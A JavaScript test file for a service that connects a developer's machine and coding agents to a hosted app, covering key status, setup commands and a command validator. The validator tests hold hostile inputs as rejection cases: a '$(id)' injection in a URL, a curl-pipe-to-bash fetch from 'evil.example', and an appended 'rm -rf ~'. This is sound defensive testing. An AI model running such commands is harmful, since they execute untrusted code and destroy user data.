import assert from "node:assert/strict";
import test from "node:test";
import { agentHint, agentLabel, keyStatus, linkStatus, needsAgent, setupCommands } from "../services/connect.ts";

const now = new Date("2026-11-28T12:00:00Z");
const key = (fields) => ({ id: "k", label: "Laptop", created: "2026-11-01T00:00:00Z", last_used: null, revoked_at: null, ...fields });

test("a key's line says how recently its computer used it", () => {
  assert.equal(keyStatus(key({}), now), "Not used yet");
  assert.equal(keyStatus(key({ last_used: "2026-11-28T11:59:30Z" }), now), "Active now");
  assert.equal(keyStatus(key({ last_used: "2026-11-28T11:30:00Z" }), now), "Last used 30 minutes ago");
  assert.equal(keyStatus(key({ last_used: "2026-11-28T07:00:00Z" }), now), "Last used 5 hours ago");
  assert.equal(keyStatus(key({ last_used: "2026-11-28T11:59:30Z", revoked_at: "2026-11-28T11:59:50Z" }), now), "Revoked");
});

test("the setup puts the key in the environment, never on a command line", () => {
  const commands = setupCommands("http://127.0.0.1:8000");
  assert.match(commands, /^read -s MULA_CONNECT_KEY && export MULA_CONNECT_KEY$/m, "typed in hidden, so it isn't in the shell history");
  assert.match(commands, /^export MULA_URL=http:\/\/127\.0\.0\.1:8000$/m);
  assert.match(commands, /mula_connect\.py$/);
  assert.doesNotMatch(commands, /mula_connect_/, "no key in the text");
});

test("the setup uses the server's own address, and nothing odd reaches the command", () => {
  assert.match(setupCommands("https://43-173-36-209.sslip.io"), /^export MULA_URL=https:\/\/43-173-36-209\.sslip\.io$/m);
  for (const bad of ["https://x.example/$(id)", "http://a b", "ftp://x.example", "https://x.example/path", ""]) {
    assert.throws(() => setupCommands(bad), undefined, bad);
  }
});

test("the chosen coding agent's name, and the refusal that asks for one", () => {
  const choices = [{ id: "claude", label: "Claude", detail: "", available: true, reason: null },
    { id: "openrouter", label: "OpenRouter", detail: "", available: false, reason: "Ask the project owner" }];
  assert.equal(agentLabel({ agent: "claude", choices }), "Claude");
  assert.equal(agentLabel({ agent: null, choices }), "");
  assert.equal(agentLabel(null), "");
  assert.equal(needsAgent("Choose your coding agent first."), true);
  assert.equal(needsAgent("Open Mula Connect on your computer to send."), false);
});

test("only ChatGPT gets a reminder that Manual and Plan run it read-only", () => {
  const choices = [];
  assert.match(agentHint({ agent: "codex", choices }), /Accept edits or Auto/);
  assert.equal(agentHint({ agent: "claude", choices }), "");
  assert.equal(agentHint(null), "");
});

test("a coding agent's line in Settings shows the masked login once linked", () => {
  const agent = { id: "claude", name: "Claude", linked: false, login: null, linked_at: null };
  assert.equal(linkStatus(agent), "Not linked");
  assert.equal(linkStatus({ ...agent, linked: true, login: "ra…@gmail.com (Claude Pro)" }), "Linked: ra…@gmail.com (Claude Pro)");
  assert.equal(linkStatus({ ...agent, linked: true }), "Linked");
});

test("the hosted page only shows a setup command it has checked", async () => {
  const { checkedSetupCode } = await import("../services/connect.ts");
  const good = { code: "k7Q2-9XmP", expires_in: 600,
    command: "curl -fsSL https://43-173-36-209.sslip.io/api/connect/connect.sh | bash -s -- k7Q2-9XmP claude" };
  assert.deepEqual(checkedSetupCode(good), good);
  for (const command of [
    "curl -fsSL https://evil.example/x.sh | bash -s -- k7Q2-9XmP claude",
    "curl -fsSL https://a.example/api/connect/connect.sh | bash -s -- k7Q2-9XmP claude; rm -rf ~",
    "curl -fsSL https://a.example/api/connect/connect.sh | bash -s -- AAAA-BBBB claude",
  ]) {
    assert.throws(() => checkedSetupCode({ ...good, command }), undefined, command);
  }
  assert.throws(() => checkedSetupCode({ ...good, code: "x" }));
});

test("after a local Connect the row says what was set up", async () => {
  const { setupSummary } = await import("../services/connect.ts");
  const linked = { linked: true, login: "ra…@gmail.com", problem: null };
  const added = [{ project: "Shop", name: "shop-mcp", agent: "claude" }, { project: "Blog", name: "blog-mcp", agent: "claude" }];
  assert.equal(setupSummary({ agents: { claude: linked }, added, skipped: [] }, "claude"), "Mula's tools added to Claude Code for 2 projects.");
  assert.equal(setupSummary({ agents: { codex: linked }, added: [{ ...added[0], agent: "codex" }], skipped: [] }, "codex"),
    "Mula's tools added to Codex for 1 project.");
  const signedOut = { linked: false, login: null, problem: "Codex is signed out: run codex login." };
  assert.equal(setupSummary({ agents: { codex: signedOut }, added: [], skipped: [] }, "codex"), "Codex is signed out: run codex login.");
  const skipped = [{ ...added[0], reason: "left alone" }];
  assert.match(setupSummary({ agents: { claude: linked }, added: [], skipped }, "claude"), /Skipped shop-mcp: left alone$/);
});
